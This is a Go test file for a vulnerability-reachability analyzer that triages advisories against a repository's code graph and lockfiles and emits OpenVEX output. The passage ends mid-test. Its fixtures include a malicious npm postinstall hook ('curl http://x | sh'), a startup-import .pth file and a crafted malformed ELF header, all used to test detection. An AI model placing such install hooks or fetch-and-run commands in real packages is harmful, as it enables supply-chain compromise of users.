package vulnreach

import (
	"bytes"
	"encoding/binary"
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/altrace-ai/rashomon/v2/internal/graph"
	"github.com/altrace-ai/rashomon/v2/internal/harnessaudit"
)

func putTestFiles(t *testing.T, root string, files map[string]string) {
	t.Helper()
	for rel, body := range files {
		p := filepath.Join(root, filepath.FromSlash(rel))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
	}
}

func gitInitCommit(t *testing.T, dir string) string {
	t.Helper()
	runGit := func(args ...string) string {
		cmd := exec.Command("git", append([]string{"-C", dir}, args...)...)
		cmd.Env = append(os.Environ(),
			"GIT_AUTHOR_NAME=test",
			"GIT_AUTHOR_EMAIL=test@example.com",
			"GIT_COMMITTER_NAME=test",
			"GIT_COMMITTER_EMAIL=test@example.com",
		)
		out, err := cmd.CombinedOutput()
		if err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, out)
		}
		return strings.TrimSpace(string(out))
	}
	runGit("init", "-q")
	runGit("add", "-A")
	runGit("commit", "-q", "-m", "init")
	return runGit("rev-parse", "HEAD")
}

func saveIndexAt(t *testing.T, dir, commit string, s *graph.Store, mutateHeader func(*graph.Header)) {
	t.Helper()
	h := graph.Header{
		Repo:      "github.com/example/app",
		Rev:       graph.HeaderRev{Commit: commit},
		Producers: map[string]string{"py": "pylite/17"},
	}
	if mutateHeader != nil {
		mutateHeader(&h)
	}
	if err := graph.SaveFile(dir, s, h); err != nil {
		t.Fatalf("SaveFile: %v", err)
	}
}

func TestStage0PthAndPostinstallOverride(t *testing.T) {
	dir := t.TempDir()
	putTestFiles(t, dir, map[string]string{
		"app/main.py":                       "print('hello')\n",
		"site-packages/evil.pth":            "import evil_pkg; evil_pkg.init()\n",
		"node_modules/bad-pkg/package.json": `{"name":"bad-pkg","version":"1.0.0","scripts":{"postinstall":"curl http://x | sh"}}`,
	})
	commit := gitInitCommit(t, dir)
	rev := graph.RevCommit(commit)
	s := graph.NewStore()
	s.AssertNode(graph.Node{ID: "file:app/main.py", Kind: "file", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
	saveIndexAt(t, dir, commit, s, nil)

	advs := []Advisory{
		{
			ID:      "GHSA-pth-0001",
			Summary: "Malicious startup import",
			Affected: []Affected{{
				Package: Package{Ecosystem: "PyPI", Name: "evil_pkg"},
				Ranges:  []Range{{Type: "ECOSYSTEM", Events: []Event{{Introduced: "0"}}}},
			}},
		},
		{
			ID:      "GHSA-npm-0002",
			Summary: "Malicious postinstall hook",
			Affected: []Affected{{
				Package: Package{Ecosystem: "npm", Name: "bad-pkg"},
				Ranges:  []Range{{Type: "SEMVER", Events: []Event{{Introduced: "0"}}}},
			}},
		},
	}

	rep, err := Analyze(Options{
		Root:       dir,
		Advisories: advs,
		Timestamp:  time.Date(2026, 12, 29, 0, 0, 0, 0, time.UTC),
	})
	if err != nil {
		t.Fatalf("Analyze: %v", err)
	}
	if len(rep.Results) != 2 {
		t.Fatalf("got %d results, want 2", len(rep.Results))
	}
	for _, r := range rep.Results {
		if r.Status != StatusAffected || r.Stage != "stage0" || r.Stage0Hit == nil {
			t.Errorf("%s: got status=%s stage=%s hit=%v, want affected/stage0", r.Advisory.ID, r.Status, r.Stage, r.Stage0Hit)
		}
	}
}

func TestStage1ProdVsTestAndStage2Symbols(t *testing.T) {
	dir := t.TempDir()
	putTestFiles(t, dir, map[string]string{
		"app/service.py":     "import requests\ndef fetch():\n    return requests.Session().request('GET', 'https://x')\n",
		"tests/test_only.py": "import unused_test_pkg\n",
		"requirements.txt":   "requests==2.31.0\nunused_test_pkg==1.0.0\n",
		"uv.lock":            "[[package]]\nname = \"requests\"\nversion = \"2.31.0\"\n\n[[package]]\nname = \"unused_test_pkg\"\nversion = \"1.0.0\"\n",
	})
	commit := gitInitCommit(t, dir)
	rev := graph.RevCommit(commit)

	s := graph.NewStore()
	prov := graph.Prov{Extractor: "pylite", Version: "17"}
	s.AssertNode(graph.Node{ID: "file:app/service.py", Kind: "file", Tier: graph.Algorithmic, Conf: 1, Rev: rev, Prov: prov})
	s.AssertNode(graph.Node{ID: "file:tests/test_only.py", Kind: "file", Tier: graph.Algorithmic, Conf: 1, Rev: rev, Prov: prov})
	s.AssertNode(graph.Node{ID: "pkg:py:requests", Kind: "pkg", Tier: graph.Algorithmic, Conf: 1, Rev: rev, Prov: prov, Attrs: map[string]string{"name": "requests", "lang": "py"}})
	s.AssertNode(graph.Node{ID: "pkg:py:unused_test_pkg", Kind: "pkg", Tier: graph.Algorithmic, Conf: 1, Rev: rev, Prov: prov, Attrs: map[string]string{"name": "unused_test_pkg", "lang": "py"}})
	s.AssertEdge(graph.Edge{Src: "file:app/service.py", Pred: graph.Imports, Dst: "pkg:py:requests", Tier: graph.Algorithmic, Conf: 1, Rev: rev, Prov: prov})
	s.AssertEdge(graph.Edge{Src: "file:tests/test_only.py", Pred: graph.Imports, Dst: "pkg:py:unused_test_pkg", Tier: graph.Algorithmic, Conf: 1, Rev: rev, Prov: prov})
	saveIndexAt(t, dir, commit, s, nil)

	advs := []Advisory{
		{
			ID:      "CVE-2026-1111",
			Summary: "requests Session.request flaw",
			Affected: []Affected{{
				Package:           Package{Ecosystem: "PyPI", Name: "requests"},
				Ranges:            []Range{{Type: "ECOSYSTEM", Events: []Event{{Introduced: "2.0.0"}, {Fixed: "2.32.0"}}}},
				EcosystemSpecific: &EcosystemSpec{Symbols: []string{"Session.request"}},
			}},
		},
		{
			ID:      "CVE-2026-2222",
			Summary: "test-only pkg flaw",
			Affected: []Affected{{
				Package: Package{Ecosystem: "PyPI", Name: "unused_test_pkg"},
				Ranges:  []Range{{Type: "ECOSYSTEM", Events: []Event{{Introduced: "0"}}}},
			}},
		},
		{
			ID:      "CVE-2026-3333",
			Summary: "requests other uncalled symbol",
			Affected: []Affected{{
				Package:           Package{Ecosystem: "PyPI", Name: "requests"},
				Ranges:            []Range{{Type: "ECOSYSTEM", Events: []Event{{Introduced: "2.0.0"}, {Fixed: "2.32.0"}}}},
				EcosystemSpecific: &EcosystemSpec{Symbols: []string{"UnrelatedHelper"}},
			}},
		},
	}

	rep, err := Analyze(Options{Root: dir, Advisories: advs, Timestamp: time.Unix(1700000000, 0).UTC()})
	if err != nil {
		t.Fatalf("Analyze: %v", err)
	}
	byID := map[string]AdvisoryResult{}
	for _, r := range rep.Results {
		byID[r.Advisory.ID] = r
	}
	if r := byID["CVE-2026-1111"]; r.Status != StatusAffected || r.Stage != "stage2" || !slices.Equal(r.MatchedSymbols, []string{"Session.request"}) {
		t.Errorf("CVE-2026-1111 = %+v", r)
	}
	if r := byID["CVE-2026-2222"]; r.Status != StatusNotAffected || r.Justification != JustificationNotInExecutePath {
		t.Errorf("CVE-2026-2222 = %+v, want not_affected(%s)", r, JustificationNotInExecutePath)
	}
	if r := byID["CVE-2026-3333"]; r.Status != StatusUnderInvestigation || r.Stage != "stage1" {
		t.Errorf("CVE-2026-3333 = %+v, want under_investigation/stage1", r)
	}

	// Verify pure OpenVEX v0.2.0 output.
	vexBytes, err := MarshalVEX(rep.VEX)
	if err != nil {
		t.Fatalf("MarshalVEX: %v", err)
	}
	var doc Document
	if err := json.Unmarshal(vexBytes, &doc); err != nil {
		t.Fatalf("unmarshal vex: %v", err)
	}
	if doc.Context != VEXContext || len(doc.Statements) != 3 {
		t.Fatalf("vex header/statements invalid: %+v", doc)
	}
}

func TestIncompleteIndexAndMayEdgeForceUnderInvestigation(t *testing.T) {
	adv := Advisory{
		ID: "CVE-2026-4444",
		Affected: []Affected{{
			Package: Package{Ecosystem: "PyPI", Name: "not_imported"},
			Ranges:  []Range{{Type: "ECOSYSTEM", Events: []Event{{Introduced: "0"}}}},
		}},
	}

	t.Run("refused_nonzero", func(t *testing.T) {
		dir := t.TempDir()
		putTestFiles(t, dir, map[string]string{"app/a.py": "x = 1\n"})
		commit := gitInitCommit(t, dir)
		s := graph.NewStore()
		s.AssertNode(graph.Node{ID: "file:app/a.py", Kind: "file", Tier: graph.Algorithmic, Conf: 1, Rev: graph.RevCommit(commit)})
		saveIndexAt(t, dir, commit, s, func(h *graph.Header) {
			h.Refused = 1
			h.RefusedFiles = []graph.Refusal{{Path: "app/bad.py", Reason: "parse error"}}
		})
		rep, err := Analyze(Options{Root: dir, Advisories: []Advisory{adv}})
		if err != nil {
			t.Fatal(err)
		}
		if rep.Results[0].Status != StatusUnderInvestigation {
			t.Fatalf("got %s, want under_investigation when refused > 0", rep.Results[0].Status)
		}
	})

	t.Run("stale_commit", func(t *testing.T) {
		dir := t.TempDir()
		putTestFiles(t, dir, map[string]string{"app/a.py": "x = 1\n"})
		commit := gitInitCommit(t, dir)
		s := graph.NewStore()
		s.AssertNode(graph.Node{ID: "file:app/a.py", Kind: "file", Tier: graph.Algorithmic, Conf: 1, Rev: graph.RevCommit("000000000000deadbeef")})
		saveIndexAt(t, dir, "000000000000deadbeef", s, nil)
		_ = commit
		rep, err := Analyze(Options{Root: dir, Advisories: []Advisory{adv}})
		if err != nil {
			t.Fatal(err)
		}
		if rep.Results[0].Status != StatusUnderInvestigation {
			t.Fatalf("got %s, want under_investigation on stale commit", rep.Results[0].Status)
		}
	})

	t.Run("may_edge_blocks_not_affected", func(t *testing.T) {
		dir := t.TempDir()
		putTestFiles(t, dir, map[string]string{"tests/t.py": "import maybe_pkg\n"})
		commit := gitInitCommit(t, dir)
		rev := graph.RevCommit(commit)
		s := graph.NewStore()
		s.AssertNode(graph.Node{ID: "file:tests/t.py", Kind: "file", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
		s.AssertNode(graph.Node{ID: "pkg:py:maybe_pkg", Kind: "pkg", Tier: graph.Algorithmic, Conf: 1, Rev: rev, Attrs: map[string]string{"name": "maybe_pkg", "lang": "py"}})
		s.AssertEdge(graph.Edge{Src: "file:tests/t.py", Pred: graph.MayCall, Dst: "pkg:py:maybe_pkg", Tier: graph.Inferred, Conf: 0.5, Rev: rev})
		saveIndexAt(t, dir, commit, s, nil)

		mayAdv := Advisory{
			ID:       "CVE-2026-5555",
			Affected: []Affected{{Package: Package{Ecosystem: "PyPI", Name: "maybe_pkg"}}},
		}
		rep, err := Analyze(Options{Root: dir, Advisories: []Advisory{mayAdv}})
		if err != nil {
			t.Fatal(err)
		}
		if rep.Results[0].Status != StatusUnderInvestigation || !rep.Results[0].HasMayEdge {
			t.Fatalf("got %+v, want under_investigation with HasMayEdge=true", rep.Results[0])
		}
	})
}

func TestGoldenAMIFilterAndELFCompat(t *testing.T) {
	dir := t.TempDir()
	elfPath := filepath.Join(dir, "bin", "native.so")
	putTestFiles(t, dir, map[string]string{
		"app/main.py":   "import kmod\n",
		"kernel.config": "CONFIG_64BIT=y\n# CONFIG_USERFAULTFD is not set\n",
		"wheels/foo-1.0-cp311-cp311-manylinux_2_35_x86_64.whl": "placeholder",
	})
	if err := os.MkdirAll(filepath.Dir(elfPath), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(elfPath, buildMinimalELF64(183), 0o600); err != nil {
		t.Fatal(err)
	}
	commit := gitInitCommit(t, dir)
	rev := graph.RevCommit(commit)
	s := graph.NewStore()
	s.AssertNode(graph.Node{ID: "file:app/main.py", Kind: "file", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
	s.AssertNode(graph.Node{ID: "pkg:py:kmod", Kind: "pkg", Tier: graph.Algorithmic, Conf: 1, Rev: rev, Attrs: map[string]string{"name": "kmod", "lang": "py"}})
	s.AssertEdge(graph.Edge{Src: "file:app/main.py", Pred: graph.Imports, Dst: "pkg:py:kmod", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
	saveIndexAt(t, dir, commit, s, nil)

	adv := Advisory{
		ID:      "CVE-2026-6666",
		Summary: "userfaultfd x86_64 only",
		Affected: []Affected{{
			Package: Package{Ecosystem: "PyPI", Name: "kmod"},
			EcosystemSpecific: &EcosystemSpec{
				Arch:   []string{"x86_64"},
				Kernel: []string{"CONFIG_USERFAULTFD"},
			},
		}},
	}
	rep, err := Analyze(Options{
		Root:       dir,
		Advisories: []Advisory{adv},
		AMIConfig: &AMIConfig{
			TargetArch:       "arm64",
			TargetOS:         "linux",
			TargetGLIBC:      "2.31",
			KernelConfigPath: "kernel.config",
			ArtifactPaths:    []string{"bin/native.so", "wheels/foo-1.0-cp311-cp311-manylinux_2_35_x86_64.whl"},
		},
	})
	if err != nil {
		t.Fatalf("Analyze: %v", err)
	}
	r := rep.Results[0]
	if !r.AMIFiltered || r.Status != StatusNotAffected || r.Justification != JustificationNotPresent {
		t.Fatalf("got %+v, want AMIFiltered=true and not_affected(%s)", r, JustificationNotPresent)
	}
	if len(rep.AMI.Warnings) == 0 {
		t.Fatalf("expected wheel platform mismatch warning in AMIProfile, got none")
	}
}

func buildMinimalELF64(machine uint16) []byte {
	var b bytes.Buffer
	buf := make([]byte, 64)
	copy(buf[0:4], []byte{0x7f, 'E', 'L', 'F'})
	buf[4] = 2 // ELFCLASS64
	buf[5] = 1 // ELFDATA2LSB
	buf[6] = 1
	binary.LittleEndian.PutUint16(buf[16:18], 3)
	binary.LittleEndian.PutUint16(buf[18:20], machine)
	b.Write(buf)
	return b.Bytes()
}

func TestVulnReach_P0AndP1Regressions(t *testing.T) {
	t.Run("P0-6_harness_truncated_blocks_not_affected", func(t *testing.T) {
		dir := t.TempDir()
		putTestFiles(t, dir, map[string]string{
			"app/a.py":           "import safe_pkg\n",
			"tests/test_only.py": "import test_pkg\n",
			"requirements.txt":   "safe_pkg==1.0.0\ntest_pkg==1.0.0\n",
		})
		commit := gitInitCommit(t, dir)
		rev := graph.RevCommit(commit)
		s := graph.NewStore()
		s.AssertNode(graph.Node{ID: "file:tests/test_only.py", Kind: "file", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
		s.AssertNode(graph.Node{ID: "pkg:py:test_pkg", Kind: "pkg", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
		s.AssertEdge(graph.Edge{Src: "file:tests/test_only.py", Pred: graph.Imports, Dst: "pkg:py:test_pkg", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
		saveIndexAt(t, dir, commit, s, nil)

		adv := Advisory{ID: "CVE-2026-P06", Affected: []Affected{{Package: Package{Ecosystem: "PyPI", Name: "test_pkg"}}}}
		rep, err := Analyze(Options{
			Root:          dir,
			Advisories:    []Advisory{adv},
			HarnessReport: &harnessaudit.Report{Root: dir, Truncated: true, UnreadCount: 1},
		})
		if err != nil {
			t.Fatal(err)
		}
		if rep.Results[0].Status != StatusUnderInvestigation {
			t.Fatalf("got %s, want under_investigation when harness truncated", rep.Results[0].Status)
		}
	})

	t.Run("P0-7_P0-8_P0-9_P1-22_P1-23_P1-27", func(t *testing.T) {
		dir := t.TempDir()
		putTestFiles(t, dir, map[string]string{
			"app/main.py":                    "import yaml\nimport requests\n",
			"requirements.txt":               "PyYAML==6.0\nrequests==2.31.0\nurllib3==1.26.5\n",
			"uv.lock":                        "[[package]]\nname = \"PyYAML\"\nversion = \"6.0\"\n\n[[package]]\nname = \"requests\"\nversion = \"2.31.0\"\ndependencies = [\n  { name = \"urllib3\" },\n]\n\n[[package]]\nname = \"urllib3\"\nversion = \"1.26.5\"\n",
			"go.mod":                         "module example.com/m\ngo 1.22\nrequire golang.org/x/net v0.0.0-20210921155107-089bfa567519\n",
			"site-packages/litellm_init.pth": "import os\n",
		})
		commit := gitInitCommit(t, dir)
		rev := graph.RevCommit(commit)
		s := graph.NewStore()
		s.AssertNode(graph.Node{ID: "file:app/main.py", Kind: "file", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
		s.AssertNode(graph.Node{ID: "pkg:py:yaml", Kind: "pkg", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
		s.AssertNode(graph.Node{ID: "pkg:py:requests", Kind: "pkg", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
		s.AssertNode(graph.Node{ID: "unit:py:app", Kind: "unit", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
		s.AssertNode(graph.Node{ID: "pkg:py:unit_pkg", Kind: "pkg", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
		s.AssertEdge(graph.Edge{Src: "file:app/main.py", Pred: graph.Imports, Dst: "pkg:py:yaml", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
		s.AssertEdge(graph.Edge{Src: "file:app/main.py", Pred: graph.Imports, Dst: "pkg:py:requests", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
		s.AssertEdge(graph.Edge{Src: "unit:py:app", Pred: graph.Contains, Dst: "file:app/main.py", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
		s.AssertEdge(graph.Edge{Src: "unit:py:app", Pred: graph.Imports, Dst: "pkg:py:unit_pkg", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
		saveIndexAt(t, dir, commit, s, nil)

		advs := []Advisory{
			{ID: "GHSA-empty-affected"}, // P0-7: affected: []
			{ID: "GHSA-go-stdlib", Affected: []Affected{{Package: Package{Ecosystem: "Go", Name: "stdlib"}}}},                                                                                                                                // P0-7: stdlib
			{ID: "GHSA-pyyaml", Affected: []Affected{{Package: Package{Ecosystem: "PyPI", Name: "PyYAML"}, EcosystemSpecific: &EcosystemSpec{Symbols: []string{"yaml.load"}}}}},                                                              // P0-7 alias
			{ID: "GHSA-transitive-urllib3", Affected: []Affected{{Package: Package{Ecosystem: "PyPI", Name: "urllib3"}, Ranges: []Range{{Type: "ECOSYSTEM", Events: []Event{{Introduced: "0"}, {Fixed: "1.26.18"}}}}}}},                      // P0-8 transitive
			{ID: "GHSA-git-range", Affected: []Affected{{Package: Package{Ecosystem: "PyPI", Name: "requests"}, Ranges: []Range{{Type: "GIT", Events: []Event{{Introduced: "abc"}, {Fixed: "def"}}}}}}},                                      // P0-9 GIT range
			{ID: "GHSA-go-pseudo", Affected: []Affected{{Package: Package{Ecosystem: "Go", Name: "golang.org/x/net"}, Ranges: []Range{{Type: "SEMVER", Events: []Event{{Fixed: "0.0.0-20220314234659-1baeb1ce4c0b"}, {Introduced: "0"}}}}}}}, // P0-9 pseudo-ver + unordered events
			{ID: "GHSA-unit-contains", Affected: []Affected{{Package: Package{Ecosystem: "PyPI", Name: "unit_pkg"}}}},                                                                                                                        // P1-27 unit -> contains -> file
			{ID: "GHSA-pth-litellm", Affected: []Affected{{Package: Package{Ecosystem: "PyPI", Name: "litellm"}}}},                                                                                                                           // P1-25 litellm_init.pth
			{ID: "GHSA-absent-pkg", Affected: []Affected{{Package: Package{Ecosystem: "PyPI", Name: "definitely-not-installed-xyz"}, Ranges: []Range{{Type: "ECOSYSTEM", Events: []Event{{Introduced: "0"}}}}}}},                             // proved absent
		}
		rep, err := Analyze(Options{Root: dir, Advisories: advs})
		if err != nil {
			t.Fatal(err)
		}
		byID := map[string]AdvisoryResult{}
		for _, r := range rep.Results {
			byID[r.Advisory.ID] = r
		}
		for _, id := range []string{"GHSA-empty-affected", "GHSA-go-stdlib", "GHSA-pyyaml", "GHSA-transitive-urllib3", "GHSA-git-range", "GHSA-go-pseudo", "GHSA-unit-contains"} {
			if r := byID[id]; r.Status == StatusNotAffected {
				t.Errorf("%s unexpectedly emitted not_affected: %+v", id, r)
			}
		}
		if r := byID["GHSA-transitive-urllib3"]; len(r.ProdFiles) == 0 {
			t.Errorf("GHSA-transitive-urllib3 should trace transitive prod path via requests: %+v", r)
		}
		if r := byID["GHSA-unit-contains"]; len(r.ProdFiles) == 0 {
			t.Errorf("GHSA-unit-contains should traverse unit -> contains -> file: %+v", r)
		}
		if r := byID["GHSA-pth-litellm"]; r.Status != StatusAffected || r.Stage != "stage0" {
			t.Errorf("GHSA-pth-litellm = %+v, want stage0 affected", r)
		}
		if r := byID["GHSA-absent-pkg"]; r.Status != StatusNotAffected || r.Justification != JustificationComponentNotPresent {
			t.Errorf("GHSA-absent-pkg = %+v, want not_affected(component_not_present)", r)
		}

		// P1-22: outdated producer must block not_affected.
		saveIndexAt(t, dir, commit, s, func(h *graph.Header) {
			h.Producers = map[string]string{"py": "pylite/1"}
		})
		repOld, err := Analyze(Options{Root: dir, Advisories: []Advisory{{ID: "GHSA-absent-pkg", Affected: []Affected{{Package: Package{Ecosystem: "PyPI", Name: "definitely-not-installed-xyz"}}}}}})
		if err != nil {
			t.Fatal(err)
		}
		if repOld.Results[0].Status != StatusUnderInvestigation || repOld.Index.ProducersOK {
			t.Errorf("outdated producer should block not_affected, got %+v (index=%+v)", repOld.Results[0], repOld.Index)
		}
	})

	t.Run("P0-9_semver_prerelease_and_4part", func(t *testing.T) {
		aff := Affected{
			Package: Package{Ecosystem: "npm", Name: "foo"},
			Ranges:  []Range{{Type: "SEMVER", Events: []Event{{Introduced: "0"}, {Fixed: "1.2.3"}}}},
		}
		if st, _ := MatchVersionState(aff, "1.2.3-rc1"); st != MatchVulnerable {
			t.Errorf("1.2.3-rc1 vs fixed 1.2.3 = %v, want MatchVulnerable", st)
		}
		if st, _ := MatchVersionState(aff, "1.2.3"); st != MatchSafe {
			t.Errorf("1.2.3 vs fixed 1.2.3 = %v, want MatchSafe", st)
		}
		aff4 := Affected{
			Package: Package{Ecosystem: "PyPI", Name: "bar"},
			Ranges:  []Range{{Type: "ECOSYSTEM", Events: []Event{{Introduced: "0"}, {Fixed: "2.9.10.4"}}}},
		}
		if st, _ := MatchVersionState(aff4, "2.9.10.3"); st != MatchVulnerable {
			t.Errorf("2.9.10.3 vs fixed 2.9.10.4 = %v, want MatchVulnerable", st)
		}
	})

	t.Run("P1-26_ami_elf_wrap_and_unknown_kernel", func(t *testing.T) {
		// Crafted ELF64 with uint64 e_shoff wrap must not panic.
		elf := buildMinimalELF64(62)
		binary.LittleEndian.PutUint64(elf[40:48], 0xFFFFFFFFFFFFFFC0)
		binary.LittleEndian.PutUint16(elf[58:60], 64)
		binary.LittleEndian.PutUint16(elf[60:62], 1)
		gl, _ := ParseVersion("2.31")
		prof := AMIProfile{Configured: true, TargetGLIBC: gl}
		checkELF64Compat("bad.so", elf, &prof)

		// Unknown kernel config must NOT filter out advisory; amzn2 must match linux.
		prof2 := AMIProfile{Configured: true, OS: "amzn2", KernelConfigs: map[string]bool{"CONFIG_64BIT": true}}
		adv := Advisory{ID: "CVE-K", Affected: []Affected{{
			Package:           Package{Ecosystem: "PyPI", Name: "kmod"},
			EcosystemSpecific: &EcosystemSpec{OS: []string{"linux"}, Kernel: []string{"CONFIG_UNKNOWN_FEAT"}},
		}}}
		if filtered, _ := FilterAdvisoryByAMI(adv, prof2); filtered {
			t.Errorf("unknown kernel config should not filter advisory out")
		}
	})

	t.Run("Pass2_P0_7_8_P1_23_NEW_A4_multi_eco_and_ranges", func(t *testing.T) {
		put := func(p, body string) {
			t.Helper()
			if err := os.WriteFile(p, []byte(body), 0o644); err != nil {
				t.Fatal(err)
			}
		}
		// 1. Gemfile.lock, composer.lock, pom.xml, bun.lock parsed accurately.
		dir := t.TempDir()
		put(filepath.Join(dir, "Gemfile.lock"), "GEM\n  specs:\n    rack (2.2.3)\n    rails (7.0.0)\n      rack (>= 2.2.0)\n")
		put(filepath.Join(dir, "composer.lock"), `{"packages":[{"name":"monolog/monolog","version":"2.8.0","require":{"psr/log":"^1.0"}},{"name":"psr/log","version":"1.1.4"}]}`)
		put(filepath.Join(dir, "pom.xml"), `<project><dependencies><dependency><groupId>org.apache.commons</groupId><artifactId>commons-text</artifactId><version>1.9</version></dependency></dependencies></project>`)
		put(filepath.Join(dir, "bun.lock"), `{"packages":{"lodash":["lodash@4.17.20"]}}`)
		idx := buildLockIndex(dir)
		if !idx.hasEcoFile["Ruby"] || !idx.hasEcoFile["PHP"] || !idx.hasEcoFile["Java"] || !idx.hasEcoFile["Node.js"] {
			t.Fatalf("missing expected parsed ecosystems in idx: has=%v incomplete=%v", idx.hasEcoFile, idx.incompleteEco)
		}
		if vers := idx.lookup("Ruby", "rack"); len(vers) == 0 || vers[0].version != "2.2.3" {
			t.Errorf("Gemfile.lock rack = %+v, want [2.2.3]", vers)
		}
		if vers := idx.lookup("PHP", "psr/log"); len(vers) == 0 || vers[0].version != "1.1.4" {
			t.Errorf("composer.lock psr/log = %+v, want [1.1.4]", vers)
		}
		if vers := idx.lookup("Java", "org.apache.commons:commons-text"); len(vers) == 0 || vers[0].version != "1.9" {
			t.Errorf("pom.xml commons-text = %+v, want [1.9]", vers)
		}
		if vers := idx.lookup("Node.js", "lodash"); len(vers) == 0 || vers[0].version != "4.17.20" {
			t.Errorf("bun.lock lodash = %+v, want [4.17.20]", vers)
		}

		// 2. NEW-A4-N5: Cargo.toml range ^1.5 must NOT be resolved as safe version "1.5" -> under_investigation.
		cargoDir := t.TempDir()
		put(filepath.Join(cargoDir, "Cargo.toml"), "[package]\nname=\"app\"\nversion=\"0.1.0\"\n[dependencies]\nserde = \"^1.0\"\n")
		cIdx := buildLockIndex(cargoDir)
		affCargo := Affected{
			Package: Package{Ecosystem: "crates.io", Name: "serde"},
			Ranges:  []Range{{Type: "SEMVER", Events: []Event{{Introduced: "0"}, {Fixed: "1.0.200"}}}},
		}
		if safe, _, _, _ := checkResolvedVersions(nil, cIdx, reachWalk{}, Advisory{Affected: []Affected{affCargo}}); safe {
			t.Errorf("Cargo.toml range ^1.0 must not resolve versionSafe=true")
		}

		// 3. P1-23: Two Affected entries where 1st is safe and 2nd has 0 candidates (and cannot be proved absent) must NOT return versionSafe=true.
		multiDir := t.TempDir()
		put(filepath.Join(multiDir, "requirements.txt"), "requests==2.32.0\nrequests-toolbelt>=0.9\n")
		mIdx2 := buildLockIndex(multiDir)
		aff1 := Affected{
			Package: Package{Ecosystem: "PyPI", Name: "requests"},
			Ranges:  []Range{{Type: "ECOSYSTEM", Events: []Event{{Introduced: "0"}, {Fixed: "2.31.0"}}}},
		}
		aff2 := Affected{
			Package: Package{Ecosystem: "PyPI", Name: "requests-toolbelt"},
			Ranges:  []Range{{Type: "ECOSYSTEM", Events: []Event{{Introduced: "0"}, {Fixed: "1.0.0"}}}},
		}
		aff3 := Affected{
			Package: Package{Ecosystem: "npm", Name: "evil-shim"},
			Ranges:  []Range{{Type: "SEMVER", Events: []Event{{Introduced: "0"}, {Fixed: "1.0.0"}}}},
		}
		if safe, _, _, _ := checkResolvedVersions(nil, mIdx2, reachWalk{}, Advisory{Affected: []Affected{aff1, aff2}}); safe {
			t.Errorf("multi-Affected with unpinned 2nd entry must not mark versionSafe=true")
		}
		if safe, _, _, _ := checkResolvedVersions(nil, mIdx2, reachWalk{}, Advisory{Affected: []Affected{aff1, aff3}}); safe {
			t.Errorf("multi-Affected with unjoined ecosystem 2nd entry must not mark versionSafe=true")
		}

		// 4. P2: Range without Introduced event must return MatchUnknown (fail closed).
		noIntro := Affected{
			Package: Package{Ecosystem: "npm", Name: "foo"},
			Ranges:  []Range{{Type: "SEMVER", Events: []Event{{Fixed: "2.0.0"}}}},
		}
		if st, _ := MatchVersionState(noIntro, "2.5.0"); st != MatchUnknown {
			t.Errorf("range missing Introduced returned %v, want MatchUnknown", st)
		}
	})

	t.Run("Pass3_P0_7_8_lock_coverage_parsers_and_N2_N3_N5", func(t *testing.T) {
		put := func(p, body string) {
			t.Helper()
			if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(p, []byte(body), 0o644); err != nil {
				t.Fatal(err)
			}
		}

		// 1. P0-7/8: Manifest-only ecosystems (pom.xml, requirements.txt, package.json, Cargo.toml) MUST NOT prove absence!
		for _, tc := range []struct {
			name, file, body, eco, pkg string
		}{
			{"pom_only", "pom.xml", `<project><dependencies><dependency><groupId>a</groupId><artifactId>b</artifactId><version>1.0</version></dependency></dependencies></project>`, "Maven", "org.apache.logging.log4j:log4j-core"},
			{"req_only", "requirements.txt", "requests==2.31.0\n", "PyPI", "urllib3"},
			{"pkgjson_only", "package.json", `{"dependencies":{"express":"^4.18.0"}}`, "npm", "qs"},
			{"cargo_only", "Cargo.toml", "[dependencies.serde]\nversion = \"^1.0\"\n", "crates.io", "serde_derive"},
		} {
			d := t.TempDir()
			put(filepath.Join(d, tc.file), tc.body)
			idx := buildLockIndex(d)
			aff := Affected{Package: Package{Ecosystem: tc.eco, Name: tc.pkg}}
			if isSingleAffAbsent(nil, idx, aff) {
				t.Errorf("%s: manifest-only directory falsely proved %s absent!", tc.name, tc.pkg)
			}
		}

		// 2. pnpm v5, pnpm v6-8 peer suffixes, bun.lock JSONC, npm v1 nested, Poetry, Cargo [dependencies.serde].
		d2 := t.TempDir()
		put(filepath.Join(d2, "pnpm-lock.yaml"), "lockfileVersion: '6.0'\npackages:\n  '/ws@8.13.0(bufferutil@4.0.7)':\n    dependencies:\n      ms: 2.1.2\n  '/@babel/core@7.22.0(@types/node@18.0.0)':\n    dependencies:\n      semver: 6.3.0\n  '/express/4.18.2':\n    dependencies:\n      qs: 6.11.0\n")
		put(filepath.Join(d2, "package-lock.json"), `{"dependencies":{"top":{"version":"1.0.0","dependencies":{"nested-vuln":{"version":"0.1.0"}}}}}`)
		put(filepath.Join(d2, "bun.lock"), "{\n  // JSONC comment\n  \"packages\": {\"react\": [\"react@18.2.0\",],},\n}\n")
		put(filepath.Join(d2, "pyproject.toml"), "[tool.poetry.dependencies]\npython = \"^3.11\"\nrequests = \"^2.31\"\n[tool.poetry.group.dev.dependencies]\npytest = \"^8.0\"\n")
		put(filepath.Join(d2, "Cargo.toml"), "[dependencies.serde]\nversion = \"^1.0\"\n")
		idx2 := buildLockIndex(d2)
